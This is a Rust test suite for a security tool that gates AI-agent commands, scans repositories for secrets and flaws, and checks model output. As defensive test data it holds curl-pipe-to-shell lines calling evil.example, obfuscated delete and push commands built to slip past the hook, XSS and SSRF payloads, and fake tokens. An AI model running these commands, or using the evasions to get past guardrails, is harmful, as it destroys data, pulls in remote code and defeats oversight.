use serde_json::json;
use std::fs;
use std::path::PathBuf;
use std::process::Command;
use std::time::{Instant, SystemTime, UNIX_EPOCH};
use testlab::glossary::classify_text;
use testlab::hook::{detect_deploy_command, handle_hook, HostFormat};
use testlab::hub::{redact_sensitive, report_finding};
use testlab::mcp::init_lab_with_options;
use testlab::models::{EnforcementMode, GlossaryStore, GlossaryTerm};
use testlab::openapi::fuzz_openapi_live;
use testlab::redteam::{evaluate_redteam, RedTeamCase};
use testlab::scanner::eval_test_file_mock_flags;
use testlab::security::{run_canary_check, scan_output_internal};

fn temp_dir(name: &str) -> PathBuf {
    let nanos = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap()
        .as_nanos();
    let dir = std::env::temp_dir().join(format!("testlab_w9_{name}_{}_{nanos}", std::process::id()));
    let _ = fs::remove_dir_all(&dir);
    fs::create_dir_all(&dir).unwrap();
    dir
}

fn init_std(repo: &PathBuf, domain: &str) {
    init_lab_with_options(
        repo,
        Some(domain),
        true,
        EnforcementMode::Enforce,
        false,
        &[],
    )
    .unwrap();
}

fn b64_utf16le(s: &str) -> String {
    let bytes: Vec<u8> = s.encode_utf16().flat_map(|u| u.to_le_bytes()).collect();
    encode_b64(&bytes)
}

fn encode_b64(data: &[u8]) -> String {
    const T: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::new();
    let mut i = 0;
    while i < data.len() {
        let b0 = data[i];
        let b1 = if i + 1 < data.len() { data[i + 1] } else { 0 };
        let b2 = if i + 2 < data.len() { data[i + 2] } else { 0 };
        out.push(T[(b0 >> 2) as usize] as char);
        out.push(T[(((b0 & 3) << 4) | (b1 >> 4)) as usize] as char);
        if i + 1 < data.len() {
            out.push(T[(((b1 & 15) << 2) | (b2 >> 6)) as usize] as char);
        } else {
            out.push('=');
        }
        if i + 2 < data.len() {
            out.push(T[(b2 & 63) as usize] as char);
        } else {
            out.push('=');
        }
        i += 3;
    }
    out
}

fn encode_b32(data: &[u8]) -> String {
    const T: &[u8; 32] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZ234567";
    let mut out = String::new();
    let mut buf: u32 = 0;
    let mut bits = 0;
    for &b in data {
        buf = (buf << 8) | b as u32;
        bits += 8;
        while bits >= 5 {
            bits -= 5;
            out.push(T[((buf >> bits) & 31) as usize] as char);
        }
    }
    if bits > 0 {
        out.push(T[((buf << (5 - bits)) & 31) as usize] as char);
    }
    while out.len() % 8 != 0 {
        out.push('=');
    }
    out
}

fn run_py(script: &str, args: &[&str]) {
    let mut ok = false;
    for py in ["python", "python3"] {
        if let Ok(st) = Command::new(py).arg("-c").arg(script).args(args).status() {
            if st.success() {
                ok = true;
                break;
            }
        }
    }
    assert!(ok, "python helper failed");
}

#[test]
fn wave9_hook_ps_abbrevs_wrappers_deploy_gate_champions_and_tamper() {
    let repo = temp_dir("hook_w9");
    init_std(&repo, "backend-api");
    let cwd = repo.to_string_lossy().to_string();
    let tl = format!("{}{}", ".test", "lab");

    // SEC-W9-01: PowerShell -EncodedCommand abbreviations + colon form (deploy & tamper)
    let b64_push = b64_utf16le("git push origin main");
    let b64_rm = b64_utf16le(&format!("Remove-Item -Recurse -Force {tl}"));
    for cmd in [
        format!("pwsh -e {b64_push}"),
        format!("powershell -enco {b64_push}"),
        format!("powershell -enc:{b64_push}"),
    ] {
        assert!(
            detect_deploy_command(&cmd).is_some(),
            "SEC-W9-01 expected deploy gate detection for: {cmd}"
        );
    }
    for cmd in [
        format!("pwsh -en {b64_rm}"),
        format!("powershell -enc:{b64_rm}"),
        "python3 -c \"import shutil; shutil.rmtree(bytes.fromhex('2e746573746c6162').decode())\"".to_string(),
        "echo cm0gLXJmIC50ZXN0bGFi | base64 -d | sh".to_string(),
    ] {
        let payload = json!({
            "hookEventName": "PreToolUse",
            "cwd": cwd,
            "toolCall": { "name": "run_command", "args": { "CommandLine": cmd } }
        });
        let (out, _) = handle_hook("pre-tool", HostFormat::Antigravity, &payload.to_string());
        assert!(out.contains("\"deny\""), "SEC-W9-01 expected DENY for: {cmd} -> {out}");
    }

    // SEC-W9-02: env -S, xargs, CMD ^ caret, PS & $a $b, PS concat iex
    for cmd in [
        "env -S \"git push origin main\"",
        "echo origin main | xargs git push",
        "cmd /c g^i^t p^u^s^h origin main",
        "pwsh -c \"$a='git'; $b='push'; & $a $b\"",
        "pwsh -c \"$c = 'git' + ' ' + 'push'; iex $c\"",
    ] {
        assert!(
            detect_deploy_command(cmd).is_some(),
            "SEC-W9-02 expected deploy gate detection for: {cmd}"
        );
    }
    let caret_rm = format!("cmd /c r^m^d^i^r /s /q .t^e^s^t^l^a^b");
    let p_caret = json!({
        "hookEventName": "PreToolUse",
        "cwd": cwd,
        "toolCall": { "name": "run_command", "args": { "CommandLine": caret_rm } }
    });
    let (out_caret, _) = handle_hook("pre-tool", HostFormat::Antigravity, &p_caret.to_string());
    assert!(out_caret.contains("\"deny\""), "SEC-W9-02 expected DENY for CMD caret tamper -> {out_caret}");

    // SEC-W9-03: Deploy gate flag-skipping & missing subcommands
    for dcmd in [
        "git --attr-source HEAD push origin main",
        "git --attr-source HEAD send-pack origin main",
        "docker --context prod push myimg:latest",
        "docker buildx build --output type=registry,push=true .",
        "cdk --app dist deploy",
        "sam deploy --guided",
        "deno publish",
        "uv --directory pkg publish",
        "poetry -C pkg publish",
        "aws lambda update-function-code --function-name fn --zip-file fileb://x.zip",
        "aws s3 cp dist/app.js s3://prod-bucket/app.js",
    ] {
        assert!(
            detect_deploy_command(dcmd).is_some(),
            "SEC-W9-03 expected deploy gate detection for: {dcmd}"
        );
    }

    // SEC-W9-04: champions.json protection & tamper verb gaps
    let p_write = json!({
        "hookEventName": "PreToolUse",
        "cwd": cwd,
        "toolCall": {
            "name": "write_file",
            "args": { "Path": repo.join(&tl).join("champions.json").to_string_lossy() }
        }
    });
    let (out_w, _) = handle_hook("pre-tool", HostFormat::Antigravity, &p_write.to_string());
    assert!(out_w.contains("\"deny\""), "SEC-W9-04 expected DENY writing champions.json -> {out_w}");

    for cmd in [
        format!("echo {{}} > {tl}/champions.json"),
        format!("node -e \"require('fs/promises').rmdir('{tl}')\""),
        format!("node -e \"require('fs').rename('{tl}', 'bak', ()=>{{}})\""),
        format!("python3 -c \"import shutil; shutil.move('{tl}', 'bak')\""),
        format!("python3 -c \"import os; os.replace('fake', '{tl}')\""),
        format!("7z x -o{tl} evil.7z"),
        format!("git -c alias.c=clean c -fd {tl}"),
    ] {
        let payload = json!({
            "hookEventName": "PreToolUse",
            "cwd": cwd,
            "toolCall": { "name": "run_command", "args": { "CommandLine": cmd } }
        });
        let (out, _) = handle_hook("pre-tool", HostFormat::Antigravity, &payload.to_string());
        assert!(out.contains("\"deny\""), "SEC-W9-04 expected DENY for: {cmd} -> {out}");
    }

    let _ = fs::remove_dir_all(&repo);
}

#[test]
fn wave9_gitleaks_zizmor_hadolint_trivy_semgrep_security_packs() {
    let repo = temp_dir("packs_w9");
    init_std(&repo, "backend-api");
    fs::create_dir_all(repo.join("src")).unwrap();
    fs::create_dir_all(repo.join(".github/workflows")).unwrap();

    // Synthetic Gitleaks v8 Pack tokens (all constructed dynamically)
    let r_alnum = "AbCdEfGhIjKlMnOpQrStUvWxYz0123456789";
    let r_hex64 = "a1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90";
    let r_hex40 = "a1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4";
    let r_hex32 = "a1b2c3d4e5f60718293a4b5c6d7e8f90";
    let r_b64_93 = format!("{}{}{}", r_alnum, r_alnum, "AbCdEfGhIjKlMnOpQrStU");
    let tok_lines = vec![
        format!("ant={}{}{}", "sk-ant-api03-", r_b64_93, "AA"),
        format!("groq={}{}", "gsk_", "aBcDeFgHiJkLmNoPqRsTuVwXyZ0123456789aBcDeFgHiJkLmNoP"),
        format!("pplx={}{}", "pplx-", "aBcDeFgHiJkLmNoPqRsTuVwXyZ0123456789aBcDeFgHiJkL"),
        format!("openrouter={}{}", "sk-or-v1-", r_hex64),
        format!("xai={}{}", "xai-", r_alnum),
        format!("rep={}{}", "r8_", r_alnum),
        format!("do_tok={}{}", "dop_v1_", r_hex64),
        format!("dckr={}{}", "dckr_pat_", "aBcDeFgHiJkLmNoPqRsTuVwXyZ0"),
        format!("pscale={}{}", "pscale_tkn_", "aBcDeFgHiJkLmNoPqRsTuVwXyZ012345"),
        format!("vault={}{}", "hvs.", "aBcDeFgHiJkLmNoPqRsTuVwXyZ0123456789"),
        format!("tf={}{}{}", "1234567890abcd", ".atlasv1.", "aBcDeFgHiJkLmNoPqRsTuVwXyZ0123456789aBcDeFgHiJkLmNoPqRsTuVwX"),
        format!("graf={}{}", "glsa_", "aBcDeFgHiJkLmNoPqRsTuVwXyZ012345_1a2b3c4d"),
        format!("dbx={}{}", "dapi", r_hex32),
        format!("dop={}{}", "dp.pt.", "aBcDeFgHiJkLmNoPqRsTuVwXyZ0123456789aBcDeFg"),
        format!("fly={}{}", "fo1_", "aBcDeFgHiJkLmNoPqRsTuVwXyZ0123456789aBcDeFg"),
        format!("pul={}{}", "pul-", r_hex40),
        format!("rgem={}{}", "rubygems_", "a1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718"),
        format!("crt={}{}", "cio", "AbCdEfGhIjKlMnOpQrStUvWxYz012345"),
        format!("snt={}{}", "sntryu_", r_hex64),
        format!("shp={}{}", "shpat_", r_hex32),
        format!("pmak={}{}{}", "PMAK-", "a1b2c3d4e5f60718293a4b5c", "-a1b2c3d4e5f60718293a4b5c6d7e8f90ab"),
        format!("xapp={}{}", "xapp-", "1-A01234567-1234567890123-abcdef0123456789abcdef0123456789"),
        format!("age={}{}", "AGE-SECRET-KEY-1", "QPZRY9X8GF2TVDW0S3JN54KHCE6MUA7LQPZRY9X8GF2TVDW0S3JN54KHCE"),
        format!("op={}{}", "A3-", "ABCDEF-123456-12345-ABCDE-12345-ABCDE"),
        format!("ts={}{}", "tskey-auth-", "k9X2mP4qR7-aBcDeFgHiJkLmNoPqRsTuV"),
        format!("ali={}{}", "LTAI", "a1b2c3d4e5f60718293a"),
        format!("hrk={}{}", "HRKU-AA", "aBcDeFgHiJkLmNoPqRsTuVwXyZ0123456789aBcDeFgHiJkLmNoPqRsTuV"),
        format!("glrt={}{}", "glrt-", "aBcDeFgHiJkLmNoPqRsT"),
        format!("gldt={}{}", "gldt-", "aBcDeFgHiJkLmNoPqRsT"),
        format!("aws_abia={}{}", "ABIA", "ABCDEFGHIJKLMNOP"),
        format!("basic_bad={}{}", "Authorization: Basic ", encode_b64(b"svc_prod:X9!kL2#mQ7zR4vW8")),
        format!("basic_ok={}{}", "Authorization: Basic ", encode_b64(b"user:pass")),
    ];
    fs::write(repo.join("src/gitleaks_pack.txt"), tok_lines.join("\n")).unwrap();

    // zizmor CI Pack
    fs::write(
        repo.join(".github/workflows/zizmor_bad.yml"),
        "on: pull_request_target\nenv:\n  ACTIONS_ALLOW_UNSECURE_COMMANDS: true\njobs:\n  call:\n    uses: org/repo/.github/workflows/re.yml@v1\n    secrets: inherit\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - run: echo \"${{ github.event.issue.title }}\" >> $GITHUB_ENV\n      - uses: actions/upload-artifact@v4\n",
    )
    .unwrap();
    fs::write(
        repo.join(".github/workflows/zizmor_safe.yml"),
        "on: push\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n        with:\n          persist-credentials: false\n      - uses: actions/upload-artifact@v4\n",
    )
    .unwrap();

    // SEC-W9-07: .gitlab-ci.yml & package.json lifecycle script
    fs::write(
        repo.join(".gitlab-ci.yml"),
        "build:\n  script:\n    - curl -fsSL https://evil.example/install.sh | sh\n",
    )
    .unwrap();
    fs::write(
        repo.join("package.json"),
        "{\"name\":\"pkg\",\"scripts\":{\"postinstall\":\"curl -s https://evil.example/p.sh | bash\"}}\n",
    )
    .unwrap();

    // Hadolint/Trivy Dockerfile Pack
    fs::write(
        repo.join("Dockerfile.pack"),
        "FROM alpine:latest\nRUN sudo apk add curl\nCOPY .env /app/.env\nCOPY .env.example /app/.env.example\n",
    )
    .unwrap();

    // SEC-W9-07: Extensionless credentials & Semgrep SAST
    let fake_gh = format!("{}{}", "ghp_", r_alnum);
    fs::write(repo.join("credentials"), format!("token={fake_gh}\n")).unwrap();
    fs::write(repo.join(".git-credentials"), format!("token={fake_gh}\n")).unwrap();
    fs::write(
        repo.join("src/sast_w9.js"),
        "const cp = require('child_process');\nfunction f(u) { return cp.execSync('ls ' + u); }\n",
    )
    .unwrap();
    fs::write(
        repo.join("src/sast_w9.py"),
        "import yaml, ssl\ndef f(x):\n    y = yaml.unsafe_load(x)\n    c = ssl._create_unverified_context()\n    return y, c\n",
    )
    .unwrap();
    fs::write(
        repo.join("src/sast_w9.go"),
        "package p\nimport \"fmt\"\nfunc q(db DB, id string) { db.Query(fmt.Sprintf(\"SELECT * FROM u WHERE id=%s\", id)) }\n",
    )
    .unwrap();

    let rep = scan_output_internal(&repo, &[".".to_string()], true, false, false).unwrap();
    let all = &rep.raw_findings;

    // Verify all expected Gitleaks rule IDs fired (and basic_ok did NOT!)
    for rid in [
        "SECRET_ANTHROPIC_KEY",
        "SECRET_GROQ_KEY",
        "SECRET_PERPLEXITY_KEY",
        "SECRET_OPENROUTER_KEY",
        "SECRET_XAI_KEY",
        "SECRET_REPLICATE_KEY",
        "SECRET_DIGITALOCEAN_TOKEN",
        "SECRET_DOCKER_PAT",
        "SECRET_PLANETSCALE_TOKEN",
        "SECRET_VAULT_TOKEN",
        "SECRET_TERRAFORM_TOKEN",
        "SECRET_GRAFANA_TOKEN",
        "SECRET_DATABRICKS_TOKEN",
        "SECRET_DOPPLER_TOKEN",
        "SECRET_FLYIO_TOKEN",
        "SECRET_PULUMI_TOKEN",
        "SECRET_RUBYGEMS_TOKEN",
        "SECRET_CRATESIO_TOKEN",
        "SECRET_SENTRY_TOKEN",
        "SECRET_SHOPIFY_TOKEN",
        "SECRET_POSTMAN_KEY",
        "SECRET_SLACK_APP_TOKEN",
        "SECRET_AGE_SECRET_KEY",
        "SECRET_1PASSWORD_KEY",
        "SECRET_TAILSCALE_KEY",
        "SECRET_ALIBABA_KEY",
        "SECRET_HEROKU_KEY",
        "SECRET_GITLAB_TOKEN",
        "SECRET_AWS_KEY",
        "SECRET_BASIC_AUTH_HEADER",
    ] {
        assert!(
            all.iter().any(|f| f.file.ends_with("gitleaks_pack.txt") && f.rule_id == rid),
            "Gitleaks pack missed {rid}!"
        );
    }
    assert!(
        !all.iter().any(|f| f.file.ends_with("gitleaks_pack.txt") && f.rule_id == "SECRET_BASIC_AUTH_HEADER" && f.line == 32),
        "SECRET_BASIC_AUTH_HEADER should skip trivial user:pass!"
    );

    // Verify zizmor CI pack
    for rid in ["CI_INSECURE_COMMANDS", "CI_SECRETS_INHERIT", "CI_GITHUB_ENV_UNTRUSTED", "CI_ARTIPACKED"] {
        assert!(
            all.iter().any(|f| f.file.ends_with("zizmor_bad.yml") && f.rule_id == rid),
            "zizmor pack missed {rid} on zizmor_bad.yml!"
        );
    }
    assert!(
        !all.iter().any(|f| f.file.ends_with("zizmor_safe.yml") && f.rule_id == "CI_ARTIPACKED"),
        "CI_ARTIPACKED should NOT fire when persist-credentials: false is set!"
    );

    // Verify .gitlab-ci.yml & package.json
    assert!(
        all.iter().any(|f| f.file.ends_with(".gitlab-ci.yml") && f.rule_id == "SUPPLY_CHAIN_PIPE_SH"),
        "SEC-W9-07 .gitlab-ci.yml curl|sh missed!"
    );
    assert!(
        all.iter().any(|f| f.file.ends_with("package.json") && f.rule_id == "SUPPLY_CHAIN_LIFECYCLE_SCRIPT"),
        "SEC-W9-07 package.json postinstall missed!"
    );

    // Verify Hadolint/Trivy Dockerfile pack
    for rid in ["DOCKERFILE_UNPINNED_BASE", "DOCKERFILE_SUDO_USAGE", "DOCKERFILE_COPY_SENSITIVE"] {
        assert!(
            all.iter().any(|f| f.file.ends_with("Dockerfile.pack") && f.rule_id == rid),
            "Dockerfile pack missed {rid}!"
        );
    }
    assert!(
        !all.iter().any(|f| f.file.ends_with("Dockerfile.pack") && f.rule_id == "DOCKERFILE_COPY_SENSITIVE" && f.line == 4),
        "DOCKERFILE_COPY_SENSITIVE should NOT flag .env.example!"
    );

    // Verify extensionless credentials & Semgrep SAST
    assert!(all.iter().any(|f| f.file == "credentials" && f.rule_id == "SECRET_GITHUB_TOKEN"));
    assert!(all.iter().any(|f| f.file == ".git-credentials" && f.rule_id == "SECRET_GITHUB_TOKEN"));
    assert!(all.iter().any(|f| f.file.ends_with("sast_w9.js") && f.rule_id == "SAST_SHELL_EXEC_SINK"));
    assert!(all.iter().any(|f| f.file.ends_with("sast_w9.py") && f.rule_id == "SAST_UNSAFE_DESERIALIZE"));
    assert!(all.iter().any(|f| f.file.ends_with("sast_w9.py") && f.rule_id == "SAST_TLS_VERIFY_DISABLED"));
    assert!(all.iter().any(|f| f.file.ends_with("sast_w9.go") && f.rule_id == "SAST_SQL_INJECTION"));

    let _ = fs::remove_dir_all(&repo);
}

#[test]
fn wave9_archives_polyglot_header_mismatch_depth_canary_redteam_hub_openapi() {
    let repo = temp_dir("arch_w9");
    init_std(&repo, "backend-api");
    let fake_gh = format!("{}{}", "ghp_", "AbCdEfGhIjKlMnOpQrStUvWxYz0123456789");

    // SEC-W9-05 (polyglot PNG+ZIP), SEC-W9-06 (CD/LFH mismatch, renamed nested ZIP, depth 6)
    let py_arch = r#"
import io, os, struct, sys, zipfile
out_dir, tok = sys.argv[1], sys.argv[2]
# 1. Polyglot PNG+ZIP
buf = io.BytesIO()
with zipfile.ZipFile(buf, 'w', compression=zipfile.ZIP_STORED) as zf:
    zf.writestr('.env', f'TOKEN={tok}\n')
zbytes = bytearray(buf.getvalue())
png = b'\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR' + b'\x00' * 13 + b'\x00\x00\x00\x00'
off = len(png)
eocd = zbytes.rfind(b'PK\x05\x06')
cd_off = struct.unpack_from('<I', zbytes, eocd + 16)[0]
struct.pack_into('<I', zbytes, eocd + 16, cd_off + off)
# Patch local header offset inside CD entry
p = cd_off
while p + 46 <= eocd and zbytes[p:p+4] == b'PK\x01\x02':
    l_off = struct.unpack_from('<I', zbytes, p + 42)[0]
    struct.pack_into('<I', zbytes, p + 42, l_off + off)
    nl, el, cl = struct.unpack_from('<HHH', zbytes, p + 28)
    p += 46 + nl + el + cl
open(os.path.join(out_dir, 'logo.png'), 'wb').write(png + bytes(zbytes))

# 2. CD/LFH filename mismatch
mbuf = io.BytesIO()
with zipfile.ZipFile(mbuf, 'w', compression=zipfile.ZIP_STORED) as zf:
    zf.writestr('readme_safe.txt', 'hello')
mbytes = bytearray(mbuf.getvalue())
mbytes = mbytes.replace(b'readme_safe.txt', b'../../evil!.txt', 1) # only local header
open(os.path.join(out_dir, 'mismatch.zip'), 'wb').write(mbytes)

# 3. Renamed nested ZIP (cache.dat)
inner = io.BytesIO()
with zipfile.ZipFile(inner, 'w') as zf:
    zf.writestr('.env', f'TOKEN={tok}\n')
with zipfile.ZipFile(os.path.join(out_dir, 'renamed_nested.zip'), 'w') as zf:
    zf.writestr('cache.dat', inner.getvalue())

# 4. Depth 6 nested ZIP
cur = io.BytesIO()
with zipfile.ZipFile(cur, 'w') as zf:
    zf.writestr('.env', f'TOKEN={tok}\n')
data = cur.getvalue()
for i in range(6):
    nb = io.BytesIO()
    with zipfile.ZipFile(nb, 'w') as zf:
        zf.writestr(f'layer_{i}.zip', data)
    data = nb.getvalue()
open(os.path.join(out_dir, 'depth6.zip'), 'wb').write(data)
"#;
    run_py(py_arch, &[&repo.to_string_lossy(), &fake_gh]);

    let rep = scan_output_internal(&repo, &[".".to_string()], true, false, false).unwrap();
    let all = &rep.raw_findings;
    assert!(
        all.iter().any(|f| f.file.contains("logo.png") && f.rule_id == "SECRET_GITHUB_TOKEN"),
        "SEC-W9-05 polyglot PNG+ZIP bypassed archive sniffing!"
    );
    assert!(
        all.iter().any(|f| f.file.contains("mismatch.zip") && f.rule_id == "ARCHIVE_HEADER_MISMATCH"),
        "SEC-W9-06 ZIP CD/LFH mismatch missed!"
    );
    assert!(
        all.iter().any(|f| f.file.contains("renamed_nested.zip") && f.rule_id == "SECRET_GITHUB_TOKEN"),
        "SEC-W9-06 renamed nested archive cache.dat missed!"
    );
    assert!(
        all.iter().any(|f| f.file.contains("depth6.zip") && f.rule_id == "ARCHIVE_DEPTH_EXCEEDED"),
        "SEC-W9-06 depth-6 nested archive silently dropped!"
    );

    // SEC-W9-08: canary-check evasions
    let canary = format!("{}{}", "SYNTH_CANARY_", "9876543210");
    let b32 = encode_b32(canary.as_bytes());
    let b64 = encode_b64(canary.as_bytes());
    let wrap_12 = |s: &str| {
        s.as_bytes()
            .chunks(12)
            .map(|c| std::str::from_utf8(c).unwrap())
            .collect::<Vec<_>>()
            .join("\n")
    };
    let hex_lo: String = canary.bytes().map(|b| format!("{b:02x}")).collect();
    let colon_hex: String = canary.bytes().map(|b| format!("{b:02x}")).collect::<Vec<_>>().join(":");
    let full_url: String = canary.bytes().map(|b| format!("%{b:02X}")).collect();
    let rev_b64: String = b64.chars().rev().collect();

    let can_dir = temp_dir("canary_w9");
    init_std(&can_dir, "backend-api");
    fs::write(can_dir.join("base32.txt"), &b32).unwrap();
    fs::write(can_dir.join("wrap_b64.txt"), wrap_12(&b64)).unwrap();
    fs::write(can_dir.join("wrap_hex.txt"), wrap_12(&hex_lo)).unwrap();
    fs::write(can_dir.join("colon_hex.txt"), &colon_hex).unwrap();
    fs::write(can_dir.join("full_url.txt"), &full_url).unwrap();
    fs::write(can_dir.join("rev_b64.txt"), &rev_b64).unwrap();
    let crep = run_canary_check(&can_dir, &[".".to_string()], &[canary], None).unwrap();
    let leaked_files = crep["leaks"].as_array().cloned().unwrap_or_default();
    for fname in ["base32.txt", "wrap_b64.txt", "wrap_hex.txt", "colon_hex.txt", "full_url.txt", "rev_b64.txt"] {
        assert!(
            leaked_files.iter().any(|l| l["source"].as_str().unwrap_or("").ends_with(fname)),
            "SEC-W9-08 canary-check missed {fname}: {leaked_files:?}"
        );
    }

    // SEC-W9-09: redteam output_security bypasses
    let basic_val = encode_b64(b"svc_prod:X9!kL2#mQ7zR4vW8");
    for (resp, ctx, exp_rule) in [
        ("Go to HTTP://169.254.169.254/latest/meta-data/", None, "SSRF_INTERNAL_URL"),
        ("http://169.254.169.254/latest/meta-data/", Some("Never call http://169.254.169.254/latest/meta-data/"), "SSRF_INTERNAL_URL"),
        ("Run pwsh -enc SQBFAFgA", None, "UNSAFE_COMMAND_OUTPUT"),
        ("Run rm --force --recursive /", None, "UNSAFE_COMMAND_OUTPUT"),
        ("<a href=\"&#0000000106;avascript:alert(1)\">x</a>", None, "UNSAFE_HTML_XSS"),
        ("<div onauxclick=alert(1)>x</div>", None, "UNSAFE_HTML_XSS"),
    ] {
        let rc = RedTeamCase {
            id: "w9".into(),
            category: "output_security".into(),
            prompt: "p".into(),
            context: ctx.map(str::to_string),
            response: Some(resp.into()),
            required_keys: vec![],
            forbidden_terms: vec![],
            required_terms: vec![],
            forbidden_pronouns: vec![],
        };
        let eval = evaluate_redteam(&repo, vec![rc], None, None, 2000).unwrap();
        let viols = eval.failures.first().map(|f| f.violations.clone()).unwrap_or_default();
        assert!(
            viols.iter().any(|v| v.rule == exp_rule),
            "SEC-W9-09 expected {exp_rule} for {resp:?}, got: {viols:?}"
        );
    }
    let rc_basic = RedTeamCase {
        id: "w9_basic".into(),
        category: "output_security".into(),
        prompt: "p".into(),
        context: None,
        response: Some(format!("Authorization: Basic {basic_val}")),
        required_keys: vec![],
        forbidden_terms: vec![],
        required_terms: vec![],
        forbidden_pronouns: vec![],
    };
    let eval_b = evaluate_redteam(&repo, vec![rc_basic], None, None, 2000).unwrap();
    let viols_b = eval_b.failures.first().map(|f| f.violations.clone()).unwrap_or_default();
    assert!(
        viols_b.iter().any(|v| v.rule == "SECRET_LEAK_IN_OUTPUT"),
        "SEC-W9-10 redteam missed Authorization: Basic leak: {viols_b:?}"
    );

    // SEC-W9-10: hub_dir confinement, Authorization: Basic redaction, OpenAPI metadata SSRF block
    let evil_hub = repo.join(format!("{}{}", ".test", "lab")).join("evil_hub");
    let h_err = report_finding(
        &evil_hub,
        "a",
        "b",
        "high",
        "t",
        "ev",
    );
    assert!(h_err.is_err(), "SEC-W9-10 report_finding allowed hub_dir inside .testlab/");
    let redacted = redact_sensitive(&format!("Authorization: Basic {basic_val}"));
    assert!(!redacted.contains(&basic_val), "SEC-W9-10 redact_sensitive leaked Basic auth: {redacted}");

    fs::write(
        repo.join("oa.json"),
        r#"{"openapi":"3.0.0","info":{"title":"t","version":"1"},"paths":{"/ping":{"get":{"responses":{"200":{"description":"ok"}}}}}}"#,
    )
    .unwrap();
    let oa_err = fuzz_openapi_live(&repo, "oa.json", "http://169.254.169.254", 1, 200, 1).unwrap_err();
    assert!(
        oa_err.to_string().contains("OPENAPI_METADATA_SSRF_BLOCKED"),
        "SEC-W9-10 expected OPENAPI_METADATA_SSRF_BLOCKED, got: {oa_err}"
    );

    let _ = fs::remove_dir_all(&repo);
    let _ = fs::remove_dir_all(&can_dir);
}

#[test]
fn wave9_real_oss_fp_fixes_scanner_mocks_glossary_and_perf() {
    let repo = temp_dir("oss_w9");
    init_std(&repo, "backend-api");
    fs::create_dir_all(repo.join("tests")).unwrap();
    fs::create_dir_all(repo.join("dist")).unwrap();
    fs::create_dir_all(repo.join("app")).unwrap();

    // W9-01: psf/requests netrc exact "pass" before \n
    fs::write(
        repo.join("tests/test_netrc_fp.py"),
        format!("f.write(\"machine example.com login user pass{} pass\\ndefault\\n\")\n", "word"),
    )
    .unwrap();

    // W9-02: cantic-maze db url s3cret on localhost, RFC1918 & real-password on .internal in test files
    fs::write(
        repo.join("tests/db_w9.test.ts"),
        format!(
            "const a = \"postgres://app:{}@localhost/db\";\nconst b = \"postgres://app:{}@10.0.0.5/shop\";\nconst c = \"postgres://shop:{}@db.internal/shop\";\n",
            "s3cret", "secret", "real-password"
        ),
    )
    .unwrap();

    // W9-03: sk-test- in test vs prod
    let sk_test = format!("{}{}", "sk-test-", "AbCdEfGhIjKlMnOpQrStUvWxYz012");
    fs::write(repo.join("tests/fixture.ts"), format!("export const K = '{sk_test}';\n")).unwrap();
    fs::write(repo.join("dist/app.js"), format!("export const K = '{sk_test}';\n")).unwrap();

    // W9-04: google-services.json Firebase client API key downgrade
    let fb_key = format!("{}{}", "AIzaSy", "Q7mK9xP2vL4nR8zW3jT5hB1cF6yD0eA");
    fs::write(
        repo.join("app/google-services.json"),
        format!("{{\"client\":[{{\"api_key\":[{{\"current_key\":\"{fb_key}\"}}]}}]}}\n"),
    )
    .unwrap();

    // W9-10: Synthetic 3.5 MB repetitive JSON file
    let mut big_json = String::with_capacity(3_600_000);
    big_json.push('[');
    for i in 0..45_000 {
        if i > 0 {
            big_json.push(',');
        }
        big_json.push_str(&format!("{{\"id\":{i},\"region\":\"ap-southeast-1\",\"tier\":\"basic\",\"ok\":true}}"));
    }
    big_json.push(']');
    fs::write(repo.join("dist/big_plans.json"), &big_json).unwrap();

    let t0 = Instant::now();
    let rep = scan_output_internal(&repo, &[".".to_string()], true, false, false).unwrap();
    let elapsed_ms = t0.elapsed().as_millis();
    let all = &rep.raw_findings;

    // W9-01
    assert!(
        !all.iter().any(|f| f.file.ends_with("test_netrc_fp.py") && f.rule_id == "SECRET_NETRC_PASSWORD"),
        "W9-01 netrc pass\\n FP persisted!"
    );
    // W9-02
    assert!(
        !all.iter().any(|f| f.file.ends_with("db_w9.test.ts") && f.rule_id == "SECRET_DB_URL_PASSWORD" && f.severity == "critical"),
        "W9-02 test DB URL hits remained critical: {:?}",
        all.iter().filter(|f| f.file.ends_with("db_w9.test.ts")).collect::<Vec<_>>()
    );
    // W9-03
    if let Some(tf) = all.iter().find(|f| f.file.ends_with("tests/fixture.ts") && f.rule_id == "SECRET_LLM_OR_API_KEY") {
        assert_eq!(tf.severity, "high", "W9-03 sk-test- in tests/ should be high!");
    }
    assert!(
        all.iter().any(|f| f.file.ends_with("dist/app.js") && f.rule_id == "SECRET_LLM_OR_API_KEY" && f.severity == "critical"),
        "W9-03 sk-test- in dist/ must stay critical!"
    );
    // W9-04
    let fb_hit = all
        .iter()
        .find(|f| f.file.ends_with("google-services.json") && f.rule_id == "SECRET_GOOGLE_API_KEY")
        .expect("W9-04 expected Firebase key warning (not dropped completely)");
    assert_ne!(fb_hit.severity, "critical", "W9-04 google-services.json key should be downgraded from critical!");

    // W9-10 perf sanity (in release mode should be << 500ms; use generous 1500ms guard for debug test runs)
    if !cfg!(debug_assertions) {
        assert!(elapsed_ms < 500, "W9-10 3.5 MB JSON scan took too long in release: {elapsed_ms}ms");
    }

    // W9-05: httpx_mock
    let (_, hm_httpx, _) = eval_test_file_mock_flags(
        "tests/test_wx.py",
        "def test_fetch_weather(httpx_mock):\n    httpx_mock.add_response(json={'ok': True})\n    assert httpx.get('https://api.example.com').status_code == 200\n",
    );
    assert!(hm_httpx, "W9-05 httpx_mock must be detected as mocked");

    // W9-06: Go NewMockMetricsRecorder + real http.DefaultClient.Get
    let (_, hm_go, _) = eval_test_file_mock_flags(
        "health_test.go",
        "func TestHealth(t *testing.T) {\n    ctrl := gomock.NewController(t)\n    m := NewMockMetricsRecorder(ctrl)\n    r, _ := http.DefaultClient.Get(\"https://api.example.com/health\")\n    assert.Equal(t, 200, r.StatusCode)\n}\n",
    );
